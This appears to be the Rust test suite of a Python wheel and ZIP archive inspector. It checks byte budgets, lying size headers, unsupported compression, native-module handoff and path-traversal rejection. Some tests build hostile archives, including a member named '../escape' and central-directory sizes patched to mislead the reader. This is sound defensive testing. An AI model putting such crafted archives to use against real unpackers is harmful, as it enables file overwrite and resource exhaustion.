        let limits = ArchiveLimits {
            max_member_uncompressed: 128 * 1024, // 128 KiB: real (~46 B) FITS; declared 150 KiB lies over
            ..ArchiveLimits::default()
        };
        struct NoopVisitor;
        impl MemberVisitor for NoopVisitor {}
        let outcome = read_wheel(
            Cursor::new(bytes),
            "demo-1.0-py3-none-any.whl",
            &sha,
            &limits,
            &mut NoopVisitor,
        );
        let inspection = match &outcome {
            ArchiveOutcome::Accepted(i) => i,
            other => panic!("a small member must Accept, got {other:?}"),
        };
        assert!(
            !inspection
                .coverage
                .gaps
                .iter()
                .any(|g| g.kind == CoverageGapKind::MemberTooLarge),
            "a small non-native member must NOT be skipped on an inflated declared size: {:?}",
            inspection.coverage.gaps
        );
    }

    #[test]
    fn lie_about_size_is_aborted_at_the_real_byte_budget() {
        let real = vec![b'z'; 1024 * 1024];
        let mut bytes = ZipBuilder::new().stored("demo/liar.bin", &real).build();
        let limits = ArchiveLimits {
            max_member_uncompressed: 512 * 1024,
            max_total_uncompressed: 4096,
            ..ArchiveLimits::default()
        };
        let inspect = |bytes: &[u8]| {
            read_wheel(
                Cursor::new(bytes),
                "demo-1.0-py3-none-any.whl",
                &sha256_hex(bytes),
                &limits,
                &mut CollectingVisitor::default(),
            )
        };

        // The ZIP reader detects this lie before our budget is reached.
        // Its InvalidData must be a hard refusal, not a coverage gap.
        set_central_dir_uncompressed_size(&mut bytes, 100);
        let outcome = inspect(&bytes);
        assert_rejected_with(
            &outcome,
            "underdeclared member",
            |v| matches!(v, ArchiveViolation::CrcMismatch { member } if member == "demo/liar.bin"),
        );
        if let ArchiveOutcome::Rejected { partial, .. } = outcome {
            assert!(partial.files.is_empty());
        }

        // Still a lie, but now the real byte budget binds one byte before
        // the reader would detect an overflow of the declared size.
        set_central_dir_uncompressed_size(&mut bytes, 4097);
        let inspection = match inspect(&bytes) {
            ArchiveOutcome::Accepted(i) => i,
            other => panic!("the byte budget must produce a gap, got {other:?}"),
        };
        assert!(inspection.files.is_empty());
        assert!(inspection.coverage.gaps.iter().any(|g| {
            g.kind == CoverageGapKind::TotalBytesCapped
                && g.location.to_string().ends_with("liar.bin")
        }));
    }

    #[test]
    fn failed_declared_size_probe_debits_only_real_output() {
        // More than one byte remains after 100, but only the first overrun
        // byte may be consumed before refusing the member.
        let body = [b'a'; 256];
        let inspect = |bytes: &[u8], budget| {
            let outcome = read_wheel(
                Cursor::new(bytes),
                "demo.zip",
                &sha256_hex(bytes),
                &ArchiveLimits {
                    max_total_uncompressed: budget,
                    ..ArchiveLimits::default()
                },
                &mut CollectingVisitor::default(),
            );
            let ArchiveOutcome::Rejected {
                violations,
                partial,
            } = outcome
            else {
                panic!("a size or checksum mismatch must reject the archive");
            };
            assert!(matches!(
                violations.as_slice(),
                [ArchiveViolation::CrcMismatch { member }] if member == "first.bin"
            ));
            partial
        };
        for builder in [
            ZipBuilder::new().stored("first.bin", &body),
            ZipBuilder::new().file("first.bin", &body),
        ] {
            let mut bytes = builder.stored("next.bin", b"x").build();
            let central = bytes.windows(4).position(|w| w == b"PK\x01\x02").unwrap();
            bytes[central + 24..central + 28].copy_from_slice(&100u32.to_le_bytes());
            let stopped = inspect(&bytes, 101);
            assert!(stopped.files.is_empty());
            assert!(matches!(
                stopped.coverage.gaps.as_slice(),
                [gap] if gap.kind == CoverageGapKind::TotalBytesCapped
                    && gap.location.member_path.as_deref() == Some("next.bin")
            ));

            let fits = inspect(&bytes, 102);
            assert!(fits.coverage.gaps.is_empty());
            assert!(matches!(
                fits.files.as_slice(),
                [file] if file.location.member_path.as_deref() == Some("next.bin")
                    && file.sha256 == sha256_hex(b"x")
            ));

            // A real EOF with a bad checksum consumes no probe byte.
            bytes[central + 24..central + 28].copy_from_slice(&(body.len() as u32).to_le_bytes());
            bytes[central + 16] ^= 1;
            let crc_only = inspect(&bytes, body.len() as u64 + 1);
            assert!(crc_only.coverage.gaps.is_empty());
            assert_eq!(crc_only.files, fits.files);
        }
    }

    /// Patch the uncompressed-size field (4 bytes, little-endian, at offset 24 from
    /// the `PK\x01\x02` signature) in EVERY central directory file header. This is
    /// the DECLARED size `ZipFile::size()` reports; patching it to a lie lets a test
    /// prove the reader does not trust it (the REAL streamed bytes still govern the
    /// budget). Note: if a zip64 extra field is present the real value lives there;
    /// our small synthetic members never use zip64, so the 32-bit field is the
    /// declared size.
    fn set_central_dir_uncompressed_size(bytes: &mut [u8], size: u32) {
        const CDH_SIG: [u8; 4] = [b'P', b'K', 0x01, 0x02];
        let mut i = 0;
        let mut patched = false;
        while i + 28 <= bytes.len() {
            if bytes[i..i + 4] == CDH_SIG {
                bytes[i + 24..i + 28].copy_from_slice(&size.to_le_bytes());
                patched = true;
            }
            i += 1;
        }
        assert!(
            patched,
            "test setup: no central directory header found to patch"
        );
    }

    #[test]
    fn unsupported_compression_member_is_a_gap_not_rejection() {
        // The `ZipWriter` only writes the methods it can encode (store/deflate
        // here), so a member using an undecodable method (e.g. bzip2 = 12, not in
        // this build's feature set) only comes from a hand-crafted archive. Build a
        // STORED member, then patch its compression-method field to 12 in the
        // CENTRAL DIRECTORY header (which is what `ZipFile::compression()` reads).
        // The reader records a coverage gap and SKIPS the content (it never tries to
        // decode), so the local-header method does not need patching.
        let mut bytes = ZipBuilder::new()
            .stored("demo/data.bin", b"some stored payload bytes")
            .build();
        set_central_dir_compression_method(&mut bytes, 12);

        let outcome = read_bytes(&bytes, "demo-1.0-py3-none-any.whl");
        match &outcome {
            ArchiveOutcome::Accepted(i) => {
                assert!(
                    i.coverage
                        .gaps
                        .iter()
                        .any(|g| g.kind == CoverageGapKind::UnsupportedCompression),
                    "expected an UnsupportedCompression gap, gaps: {:?}",
                    i.coverage.gaps
                );
            }
            ArchiveOutcome::Rejected { violations, .. } => {
                panic!("unsupported compression should be a gap, not Rejected: {violations:?}");
            }
        }
    }

    /// Patch the compression-method field (2 bytes, little-endian, at offset 10
    /// from the 4-byte `PK\x01\x02` signature) in EVERY central directory file
    /// header. This is the field `ZipFile::compression()` reads, so the reader sees
    /// the member as using `method` without us needing an encoder for it.
    fn set_central_dir_compression_method(bytes: &mut [u8], method: u16) {
        const CDH_SIG: [u8; 4] = [b'P', b'K', 0x01, 0x02];
        let mut i = 0;
        let mut patched = false;
        while i + 12 <= bytes.len() {
            if bytes[i..i + 4] == CDH_SIG {
                bytes[i + 10] = (method & 0xff) as u8;
                bytes[i + 11] = (method >> 8) as u8;
                patched = true;
            }
            i += 1;
        }
        assert!(
            patched,
            "test setup: no central directory header found to patch"
        );
    }

    // ---- sdist / non-wheel ----------------------------------------------------

    #[test]
    fn tar_gz_is_unsupported_not_inspected() {
        // The wheel-only milestone: a `.tar.gz` is a single Unsupported gap; we do
        // NOT claim sdist coverage. `unsupported_sdist` is the entry point.
        let outcome = unsupported_sdist("demo-1.0.tar.gz", &"a".repeat(64));
        let inspection = match &outcome {
            ArchiveOutcome::Accepted(i) => i,
            other => panic!("an sdist must Accept-with-gap, got {other:?}"),
        };
        assert!(inspection
            .coverage
            .gaps
            .iter()
            .any(|g| g.kind == CoverageGapKind::Unsupported));
        assert!(!is_wheel_filename("demo-1.0.tar.gz"));
        assert!(is_wheel_filename("demo-1.0-py3-none-any.whl"));
    }

    #[test]
    fn non_wheel_zip_is_a_generic_archive_subject() {
        let bytes = ZipBuilder::new().file("notes/readme.txt", b"hi").build();
        let outcome = read_bytes(&bytes, "bundle.zip");
        let inspection = match &outcome {
            ArchiveOutcome::Accepted(i) => i,
            other => panic!("a clean generic zip must Accept, got {other:?}"),
        };
        match &inspection.subject {
            InspectionSubject::GenericArchive(id) => {
                assert_eq!(id.filename, "bundle.zip");
                assert_eq!(id.sha256, sha256_hex(&bytes));
            }
            other => panic!("expected GenericArchive subject, got {other:?}"),
        }
    }

    // ---- native member handoff ------------------------------------------------

    #[test]
    fn native_member_below_cap_yields_a_full_buffer() {
        let native_body = b"\x7fELF\x02\x01\x01\x00 fake native module bytes for handoff";
        let bytes = ZipBuilder::new()
            .file("demo/_core.abi3.so", native_body)
            .file("demo-1.0.dist-info/METADATA", b"Name: demo\nVersion: 1.0\n")
            .build();
        let sha = sha256_hex(&bytes);
        let mut visitor = CollectingVisitor::default();
        let outcome = read_wheel(
            Cursor::new(bytes),
            "demo-1.0-py3-none-any.whl",
            &sha,
            &ArchiveLimits::default(),
            &mut visitor,
        );
        assert!(
            !outcome.is_rejected(),
            "a wheel with a native module is fine"
        );
        assert_eq!(visitor.native.len(), 1, "exactly one native handoff");
        match &visitor.native[0] {
            NativeMemberHandoff::Buffered {
                bytes,
                sha256,
                location,
            } => {
                assert_eq!(bytes.as_slice(), native_body);
                assert_eq!(sha256, &sha256_hex(native_body));
                assert!(location.to_string().ends_with("_core.abi3.so"));
            }
            NativeMemberHandoff::Streaming { .. } => {
                panic!("a small native member must be Buffered, not Streaming")
            }
        }
    }

    #[test]
    fn native_member_above_cap_yields_streaming_view_and_truncated_gap() {
        // A native member larger than the native-parse cap must be a Streaming view
        // (hash + header window + printable strings), and a NativeTruncated gap.
        let mut native_body = Vec::new();
        native_body.extend_from_slice(b"\x7fELF\x02\x01\x01\x00");
        native_body.extend_from_slice(b"PYTHON_BOOTSTRAP_STRING ");
        native_body.resize(256 * 1024, 0u8); // pad with zeros past the cap
        let bytes = ZipBuilder::new()
            .file("demo/_big.abi3.so", &native_body)
            .build();
        let sha = sha256_hex(&bytes);
        let limits = ArchiveLimits {
            // Below the member size so it requires the streaming fallback.
            max_member_uncompressed: 1024,
            max_total_uncompressed: 512 * 1024 * 1024,
            max_compression_ratio: 1_000_000,
            ..ArchiveLimits::default()
        };
        let mut visitor = CollectingVisitor::default();
        let outcome = read_wheel(
            Cursor::new(bytes),
            "demo-1.0-py3-none-any.whl",
            &sha,
            &limits,
            &mut visitor,
        );
        let inspection = match &outcome {
            ArchiveOutcome::Accepted(i) => i,
            other => panic!("a large native member is a coverage limit, got {other:?}"),
        };
        // A coverage gap for the oversized member.
        assert!(inspection
            .coverage
            .gaps
            .iter()
            .any(|g| g.location.to_string().ends_with("_big.abi3.so")));
        // And a Streaming handoff with the full-member hash and a header window.
        assert_eq!(visitor.native.len(), 1);
        match &visitor.native[0] {
            NativeMemberHandoff::Streaming {
                sha256,
                size,
                header_window,
                printable_strings,
                ..
            } => {
                assert_eq!(sha256, &sha256_hex(&native_body));
                assert_eq!(*size, native_body.len() as u64);
                assert!(!header_window.is_empty());
                assert!(header_window.len() as u64 <= NATIVE_HEADER_WINDOW_BYTES);
                assert!(
                    printable_strings
                        .iter()
                        .any(|s| s.contains("PYTHON_BOOTSTRAP_STRING")),
                    "the printable-string scan should find embedded ASCII"
                );
            }
            NativeMemberHandoff::Buffered { .. } => {
                panic!("an above-cap native member must be Streaming, not Buffered")
            }
        }
    }

    #[test]
    fn native_view_accounts_for_simultaneous_limits_and_exact_eof() {
        let body = b"0123456789abcdef";
        let bytes = ZipBuilder::new().stored("demo/mod.so", body).build();
        let sha = sha256_hex(&bytes);
        let digest = sha256_hex(body);
        for (member, total) in [(8, 8), (8, 15), (8, 16), (15, 16), (16, 15), (16, 16)] {
            let limits = ArchiveLimits {
                max_member_uncompressed: member,
                max_total_uncompressed: total,
                ..ArchiveLimits::default()
            };
            let mut visitor = CollectingVisitor::default();
            let ArchiveOutcome::Accepted(inspection) =
                read_wheel(Cursor::new(&bytes), "demo.zip", &sha, &limits, &mut visitor)
            else {
                panic!("a byte limit is not a structural rejection")
            };
            let has = |kind| inspection.coverage.gaps.iter().any(|gap| gap.kind == kind);
            assert_eq!(
                has(CoverageGapKind::NativeTruncated),
                member < 16 || total < 16
            );
            assert_eq!(has(CoverageGapKind::MemberTooLarge), member < 16);
            assert_eq!(has(CoverageGapKind::TotalBytesCapped), total < 16);
            assert_eq!(inspection.coverage.members_total, 1);
            assert_eq!(inspection.coverage.members_enumerated, 1);
            assert_eq!(
                inspection.coverage.members_inspected,
                usize::from(member == 16 && total == 16)
            );
            if total < 16 {
                // Even if the probe returned the last byte, EOF (and the CRC)
                // was never checked. There must be no usable member digest.
                assert!(visitor.native.is_empty() && inspection.files.is_empty());
                assert!(inspection.coverage.gaps.iter().all(|g| g.sha256.is_none()));
                continue;
            }
            let [file] = inspection.files.as_slice() else {
                panic!("expected one verified member identity");
            };
            assert_eq!(
                file.location,
                SubjectLocation::member("demo.zip", "demo/mod.so")
            );
            assert_eq!(file.kind, ArtifactFileKind::NativeModule);
            assert_eq!(file.size, 16);
            assert_eq!(file.sha256, digest);
            match visitor.native.as_slice() {
                [NativeMemberHandoff::Buffered { bytes, sha256, .. }] => {
                    assert_eq!(member, 16);
                    assert_eq!(bytes, body);
                    assert_eq!(sha256, &digest);
                }
                [NativeMemberHandoff::Streaming {
                    size,
                    sha256,
                    header_window,
                    printable_strings,
                    ..
                }] => {
                    assert!(member < 16);
                    assert_eq!(*size, file.size);
                    assert_eq!(sha256, &digest);
                    assert_eq!(header_window, body);
                    assert_eq!(printable_strings, &["0123456789abcdef"]);
                }
                other => panic!("unexpected handoffs: {other:?}"),
            }
        }
    }

    /// A visitor that sums the REAL streamed bytes the reader reported across all
    /// native handoffs (the `Streaming.size`, or the `Buffered` body length), so a
    /// test can assert the total decompression the reader performed is bounded.
    #[derive(Default)]
    struct ByteCountingVisitor {
        streaming_count: usize,
        total_native_bytes: u64,
    }

    impl MemberVisitor for ByteCountingVisitor {
        fn on_native_member(&mut self, handoff: NativeMemberHandoff) {
            match handoff {
                NativeMemberHandoff::Streaming { size, .. } => {
                    self.streaming_count += 1;
                    self.total_native_bytes = self.total_native_bytes.saturating_add(size);
                }
                NativeMemberHandoff::Buffered { bytes, .. } => {
                    self.total_native_bytes =
                        self.total_native_bytes.saturating_add(bytes.len() as u64);
                }
            }
        }
    }

    #[test]
    fn archive_total_budget_debits_aborted_and_native_members() {
        // REGRESSION (T1.1 + B7 routing): native routing must use the REAL streamed
        // size, NOT the attacker-controlled DECLARED size, and the shared
        // total-uncompressed budget must still bound the work.
        //
        // Build 5 highly-compressible `.so` members, each REAL size 100 KiB but
        // DECLARING 150 KiB (a lie patched into the central directory). With the
        // per-member cap at 128 KiB (ABOVE the real size), the inflated declared size no
        // longer downgrades these small modules to a streaming view - their real bytes
        // FIT, so they are BUFFERED for B7's deep parse. The TOTAL budget (200 KiB) still
        // caps the work: only the first ~2 members buffer; the rest read NOTHING once the
        // budget is exhausted (TotalBytesCapped).
        const MEMBER_REAL: usize = 100 * 1024;
        const N: usize = 5;
        let body = vec![0u8; MEMBER_REAL]; // zeros: deflate to almost nothing
        let mut b = ZipBuilder::new();
        for i in 0..N {
            b = b.file(&format!("demo/_ext{i}.abi3.so"), &body);
        }
        let mut bytes = b.build();
        // The declared 150 KiB exceeds the 128 KiB cap, but the real 100 KiB
        // still fits in the buffer and must reach the deep parser.
        set_central_dir_uncompressed_size(&mut bytes, 150 * 1024);
        let sha = sha256_hex(&bytes);

        let limits = ArchiveLimits {
            max_member_uncompressed: (MEMBER_REAL + 28 * 1024) as u64, // 128 KiB: real bytes (100 KiB) FIT; only the declared 150 KiB "lies" oversized
            max_total_uncompressed: (2 * MEMBER_REAL) as u64,          // 200 KiB: ~2 members fit
            max_compression_ratio: 1_000_000_000, // never let the ratio be the trigger
            ..ArchiveLimits::default()
        };

        let mut visitor = ByteCountingVisitor::default();
        let outcome = read_wheel(
            Cursor::new(bytes),
            "demo-1.0-py3-none-any.whl",
            &sha,
            &limits,
            &mut visitor,
        );
        let inspection = match &outcome {
            ArchiveOutcome::Accepted(i) => i,
            other => panic!("oversized native members are a coverage limit, got {other:?}"),
        };

        // The reader STOPPED after the total budget was exhausted: the bytes it
        // actually decompressed across all native members must be within the total
        // budget plus at most one member's slack, NOT ~5 members' worth.
        assert!(
            visitor.total_native_bytes <= limits.max_total_uncompressed + MEMBER_REAL as u64,
            "total decompressed native bytes ({}) must stay within the total budget \
             plus one member's slack ({}), not ~{} members ({}); the budget was bypassed",
            visitor.total_native_bytes,
            limits.max_total_uncompressed + MEMBER_REAL as u64,
            N,
            (N * MEMBER_REAL) as u64,
        );
        // The inflated DECLARED size (150 KiB) no longer routes these members: their REAL
        // bytes (100 KiB) fit the 128 KiB cap, so they are BUFFERED for B7's deep parse,
        // NOT downgraded to a streaming view. No member streams.
        assert_eq!(
            visitor.streaming_count, 0,
            "an inflated declared size must NOT downgrade a small native member to streaming"
        );
        // No member's REAL bytes exceed the per-member cap, so there is no MemberTooLarge
        // gap and no truncated deep parse.
        let member_too_large = inspection
            .coverage
            .gaps
            .iter()
            .filter(|g| g.kind == CoverageGapKind::MemberTooLarge)
            .count();
        assert_eq!(member_too_large, 0, "no member's REAL bytes exceed the cap");
        let native_truncated = inspection
            .coverage
            .gaps
            .iter()
            .filter(|g| g.kind == CoverageGapKind::NativeTruncated)
            .count();
        assert_eq!(
            native_truncated, 0,
            "fitting native members are not truncated"
        );
        // The TOTAL budget (200 KiB) still bounds the work: only the first two members
        // buffer; the rest are TotalBytesCapped once the budget is exhausted.
        let total_capped = inspection
            .coverage
            .gaps
            .iter()
            .filter(|g| g.kind == CoverageGapKind::TotalBytesCapped)
            .count();
        assert_eq!(
            total_capped,
            N - 2,
            "members past the total budget are TotalBytesCapped"
        );
    }

    // ---- helper unit checks ---------------------------------------------------

    #[test]
    fn printable_scanner_bounds_single_giant_run() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // REGRESSION (T3.8): a single long printable run with NO separator never
        // hits `flush_current`, so `captured_bytes` (only bumped on flush) used to
        // stay 0 and the in-progress `current` grew without bound. Feed several MiB
        // of one uninterrupted printable run and assert the retained bytes stay
        // capped both DURING the stream (the in-progress run) and at finish.
        let mut scanner = PrintableScanner::new();
        let chunk = vec![b'A'; 64 * 1024]; // all printable, no separator byte
        let mut fed: u64 = 0;
        for _ in 0..64 {
            scanner.feed(&chunk); // 64 * 64 KiB = 4 MiB total, far past the 1 MiB cap
            fed += chunk.len() as u64;
            // The in-progress run must never exceed the global capture cap.
            assert!(
                scanner.current.len() <= PrintableScanner::MAX_CAPTURED_BYTES,
                "the in-progress run ({}) must stay within MAX_CAPTURED_BYTES ({})",
                scanner.current.len(),
                PrintableScanner::MAX_CAPTURED_BYTES,
            );
        }
        assert!(fed > PrintableScanner::MAX_CAPTURED_BYTES as u64);
        // At finish the retained run is flushed; the single string must still be
        // bounded by the capture cap, NOT the multi-MiB amount fed.
        let strings = scanner.finish();
        let retained: usize = strings.iter().map(|s| s.len()).sum();
        assert!(
            retained <= PrintableScanner::MAX_CAPTURED_BYTES,
            "retained printable bytes ({retained}) must stay within MAX_CAPTURED_BYTES ({})",
            PrintableScanner::MAX_CAPTURED_BYTES,
        );
    }

    #[test]
    fn pep503_name_normalization() {
        assert_eq!(normalize_project_name("Foo.Bar_baz"), "foo-bar-baz");
        assert_eq!(normalize_project_name("foo---bar"), "foo-bar");
        assert_eq!(normalize_project_name("Django"), "django");
        // Equal under normalization.
        assert_eq!(
            normalize_project_name("zope.interface"),
            normalize_project_name("zope-interface")
        );
    }

    #[test]
    fn windows_path_detection() {
        assert!(has_windows_path("a\\b"));
        assert!(has_windows_path("C:/x"));
        assert!(has_windows_path("z:\\x"));
        assert!(has_windows_path("//server/share"));
        assert!(!has_windows_path("a/b/c"));
        assert!(!has_windows_path("demo/__init__.py"));
        // A literal tilde without a numeric generation and a long extension are
        // not possible generated 8.3 aliases, so ordinary portable names remain
        // accepted.
        assert!(!has_windows_path("demo/module~beta.py"));
        assert!(!has_windows_path("demo/module~1.long"));
    }

    #[test]
    fn dotdot_segment_detection() {
        assert!(has_dotdot_segment("a/../b"));
        assert!(has_dotdot_segment(".."));
        assert!(has_dotdot_segment("../x"));
        assert!(has_dotdot_segment("x/.."));
        assert!(!has_dotdot_segment("a..b")); // a `..` inside a name is fine
        assert!(!has_dotdot_segment("demo/mod.py"));
    }

    #[test]
    fn member_classification() {
        assert_eq!(
            classify_member("demo/_core.abi3.so"),
            ArtifactFileKind::NativeModule
        );
        assert_eq!(
            classify_member("demo/bootstrap.pth"),
            ArtifactFileKind::PthFile
        );
        assert_eq!(classify_member("demo/x.start"), ArtifactFileKind::StartFile);
        assert_eq!(
            classify_member("sitecustomize.py"),
            ArtifactFileKind::SiteCustomize
        );
        assert_eq!(
            classify_member("demo/mod.py"),
            ArtifactFileKind::PythonSource
        );
        assert_eq!(classify_member("demo/x.wasm"), ArtifactFileKind::WasmModule);
        assert_eq!(classify_member("demo/run.sh"), ArtifactFileKind::Script);
        assert_eq!(
            classify_member("demo-1.0.dist-info/METADATA"),
            ArtifactFileKind::DistInfoMetadata
        );
        assert_eq!(classify_member("demo/data.json"), ArtifactFileKind::Other);
    }

    #[test]
    fn wheel_filename_parsing() {
        let w = parse_wheel_filename("demo-1.0-py3-none-any.whl").unwrap();
        assert_eq!(w.name, "demo");
        assert_eq!(w.version, "1.0");
        // A build tag is tolerated (name+version are still the first two fields).
        let w = parse_wheel_filename("foo_bar-2.3.4-1-cp311-cp311-linux_x86_64.whl").unwrap();
        assert_eq!(w.name, "foo_bar");
        assert_eq!(w.version, "2.3.4");
        assert!(parse_wheel_filename("not-a-wheel.txt").is_none());
    }

    #[test]
    fn rejected_outcome_still_carries_partial_evidence() {
        // A rejected wheel must still populate `partial` with the files it could
        // read, so evidence is available even on rejection.
        let bytes = ZipBuilder::new()
            .file("demo/__init__.py", b"ok")
            .file("../escape", b"evil")
            .build();
        let outcome = read_bytes(&bytes, "demo-1.0-py3-none-any.whl");
        match &outcome {
            ArchiveOutcome::Rejected {
                partial,
                violations,
            } => {
                assert!(!violations.is_empty());
                // The benign member was still inspected into the partial.
                assert!(
                    partial
                        .files
                        .iter()
                        .any(|f| f.location.to_string().ends_with("demo/__init__.py")),
                    "partial inspection should carry the readable member as evidence"
                );
            }
            ArchiveOutcome::Accepted(_) => panic!("a traversal member must be Rejected"),
        }
    }

    #[test]
    fn archive_outcome_partial_not_readable_as_clean() {
        // REGRESSION (T3.10): the class-erasing `ArchiveOutcome::inspection()` helper
        // (which returned the inner inspection for BOTH Accepted and Rejected) is
        // gone, so a rejected wheel's `partial` evidence can NEVER be read as a clean
        // inspection. The only way to the evidence is through the `Rejected` arm; the
        // `Accepted` arm yields nothing for a rejected outcome. This is enforced at
        // compile time (there is no longer an accessor that elides the variant); the
        // assertions below pin the runtime behavior.
        let bytes = ZipBuilder::new()
            .file("demo/__init__.py", b"ok")
            .file("../escape", b"evil")
            .build();
        let outcome = read_bytes(&bytes, "demo-1.0-py3-none-any.whl");
        assert!(
            outcome.is_rejected(),
            "a traversal member must make the outcome Rejected"
        );
        // The evidence is reachable ONLY via the Rejected arm. A caller cannot get
        // an `&ArtifactInspection` without first acknowledging the rejection.
        let partial = match &outcome {
            ArchiveOutcome::Rejected { partial, .. } => partial,
            ArchiveOutcome::Accepted(_) => {
                panic!("a rejected wheel must never present as Accepted")
            }
        };
        assert!(
            partial
                .files
                .iter()
                .any(|f| f.location.to_string().ends_with("demo/__init__.py")),
            "the partial still carries readable evidence, but only behind the Rejected variant"
        );
    }

    #[test]
    fn inspection_is_serde_round_trippable() {
        // The Accepted inspection is the A3 model, which must still round-trip.
        let bytes = clean_wheel_bytes();
        let outcome = read_bytes(&bytes, "demo-1.0-py3-none-any.whl");
        let inspection = match &outcome {
            ArchiveOutcome::Accepted(i) => i,
            other => panic!("a clean wheel must be Accepted, got {other:?}"),
        };
        let json = serde_json::to_string(inspection).unwrap();
        let back: ArtifactInspection = serde_json::from_str(&json).unwrap();
        assert_eq!(&back, inspection);
    }
}
